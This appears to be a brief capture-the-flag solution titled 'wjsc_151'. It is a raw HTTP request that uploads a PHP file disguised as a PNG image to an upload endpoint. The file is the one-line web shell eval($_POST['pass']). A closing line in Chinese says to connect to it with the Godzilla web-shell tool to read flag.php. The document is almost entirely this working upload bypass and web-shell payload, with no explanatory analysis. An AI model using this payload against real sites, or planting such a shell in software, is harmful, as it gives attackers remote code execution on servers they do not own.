# wjsc_151

```http
POST /upload.php HTTP/1.1
Host: IP:PORT
Connection: keep-alive
Content-Length: 208
sec-ch-ua-platform: "Windows"
X-Requested-With: XMLHttpRequest
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36
Accept: application/json, text/javascript, */*; q=0.01
sec-ch-ua: "Google Chrome";v="143", "Chromium";v="143", "Not A(Brand";v="24"
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryx8QGCo4BlwDZc0tf
sec-ch-ua-mobile: ?0
Origin: IP:PORT
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: IP:PORT
Accept-Encoding: gzip, deflate, br, zstd
Accept-Language: zh-CN,zh;q=0.9

------WebKitFormBoundaryx8QGCo4BlwDZc0tf
Content-Disposition: form-data; name="file"; filename="1.php"
Content-Type: image/png

<?php
eval($_POST["pass"]);

------WebKitFormBoundaryx8QGCo4BlwDZc0tf--
```

使用 godzilla 连接 `IP:PORT/upload/1.php` 查看 `flag.php`